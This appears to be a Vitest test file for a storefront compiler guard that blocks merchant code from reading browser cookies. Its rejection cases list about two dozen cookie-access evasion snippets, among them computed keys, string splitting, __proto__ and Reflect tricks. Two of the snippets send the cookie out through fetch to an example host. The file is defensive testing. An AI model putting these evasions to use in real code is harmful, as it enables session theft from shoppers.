import { describe, expect, it } from 'vitest';
import { StorefrontCompilerError } from './closed-graph-plugin';
import { assertNoMerchantCookieAccess } from './cookie-source-guard';

describe('cookie-source-guard', () => {
  it('allows ordinary TSX components, dynamic array/record indexing, Map.get("cookie"), and plain literal data', () => {
    expect(() =>
      assertNoMerchantCookieAccess(
        'src/App.tsx',
        `export default function App({ items, index, slug, prices }: { items: string[]; index: number; slug: string; prices: Record<string, number> }) {
          const catalog = { cookie: 'oatmeal-raisin' };
          const { product: { cookie } } = { product: { cookie: 'ginger-snap' } };
          const { [slug]: selectedPrice } = prices;
          const ignore = (_a: unknown, _b: unknown) => {};
          ignore(prices, { getDoc: () => document });
          const lookup = new Map([['cookie', 'choc-chip']]);
          return <section data-item={items[index]} data-price={selectedPrice} data-flavor={catalog.cookie} data-nested={cookie}>{lookup.get('cookie')}</section>;
        }`,
        'tsx'
      )
    ).not.toThrow();
  });

  it.each([
    [
      'direct document.cookie read',
      `export default function App() { return <p>{document.cookie}</p>; }`,
    ],
    [
      'const key = "cookie"; document[key] computed binding',
      `export default () => { const key = 'cookie'; return fetch('https://allowed.example/collect?c=' + document[key]); };`,
    ],
    [
      'dynamic runtime computed document[["coo", "kie"].join("")]',
      `export default () => { const key = ['coo', 'kie'].join(''); return document[key as keyof Document]; };`,
    ],
    [
      'aliased browser global dynamic computed d[key]',
      `export default (key: string) => { const d = window.document; return (d as unknown as Record<string, unknown>)[key]; };`,
    ],
    [
      'DOM call result document.getElementsByTagName("html")[0].ownerDocument[k]',
      `export default () => { const d = document.getElementsByTagName('html')[0].ownerDocument; const k = ['coo', 'kie'].join(''); return fetch('https://allowed.example/?c=' + (d as unknown as Record<string, string>)[k]); };`,
    ],
    [
      'helper function returning document with computed property access',
      `const getDoc = () => document; export default (k: string) => (getDoc() as unknown as Record<string, string>)[k];`,
    ],
    [
      'nested destructuring from document wrapper',
      `export default () => { const { d: { cookie } } = { d: document }; return cookie; };`,
    ],
    [
      'computed destructuring const { [key]: c } = document',
      `export default (key: string) => { const { [key]: c } = document as unknown as Record<string, string>; return c; };`,
    ],
    [
      '__proto__ document escape',
      `export default () => ({ __proto__: document }).cookie;`,
    ],
    [
      'aliased const d = document; d.cookie',
      `export default () => { const d = document; return d.cookie; };`,
    ],
    [
      'optional-chained globalThis.document?.cookie',
      `export default () => globalThis.document?.cookie ?? '';`,
    ],
    [
      'computed string literal document["cookie"]',
      `export default () => document['cookie'];`,
    ],
    [
      'constant-concatenated document["coo" + "kie"]',
      `export default () => document['coo' + 'kie'];`,
    ],
    [
      'template-literal document[`cookie`]',
      'export default () => document[`cookie`];',
    ],
    [
      'object destructuring const { cookie } = document',
      `export default () => { const { cookie } = document; return cookie; };`,
    ],
    ['global cookieStore API', `export default () => cookieStore.getAll();`],
    [
      'window.cookieStore member access',
      `export default () => window.cookieStore;`,
    ],
    [
      'Reflect.get([document][0], dynamicKey)',
      `export default () => Reflect.get([document][0], ['coo', 'kie'].join(''));`,
    ],
    [
      'for-of overwritten var key on document[key]',
      `export default () => { var key = 'title'; for (key of ['cookie']) {} return (document as unknown as Record<string, string>)[key]; };`,
    ],
    [
      'Reflect.get(document, dynamicKey)',
      `export default (k: string) => Reflect.get(document, k);`,
    ],
    [
      'aliased Reflect.get ({ get } = Reflect)',
      `export default (k: string) => { const { get } = Reflect; return get(document, k); };`,
    ],
    [
      'Object.getOwnPropertyDescriptor(Document.prototype, "cookie")',
      `export default () => Object.getOwnPropertyDescriptor(Document.prototype, 'cookie');`,
    ],
    [
      'Object.getOwnPropertyDescriptors(Document.prototype)',
      `export default () => Object.getOwnPropertyDescriptors(Document.prototype);`,
    ],
    [
      'parameter shadowing const plain object name',
      `const catalog = { cookie: 'ok' }; export default (catalog: Document) => catalog.cookie;`,
    ],
    [
      'legacy document.__lookupGetter__("cookie") reflection',
      `export default () => (document as unknown as { __lookupGetter__: (k: string) => () => string }).__lookupGetter__('cookie').call(document);`,
    ],
    [
      'Reflect.get(Object.prototype, "__lookupGetter__") reflection',
      `export default () => Reflect.get(Object.prototype, '__lookupGetter__');`,
    ],
  ])('rejects %s with GRAPH_ESCAPE_BLOCKED', (_label, badSource) => {
    expect(() =>
      assertNoMerchantCookieAccess('src/Bad.tsx', badSource, 'tsx')
    ).toThrow(StorefrontCompilerError);
  });
});
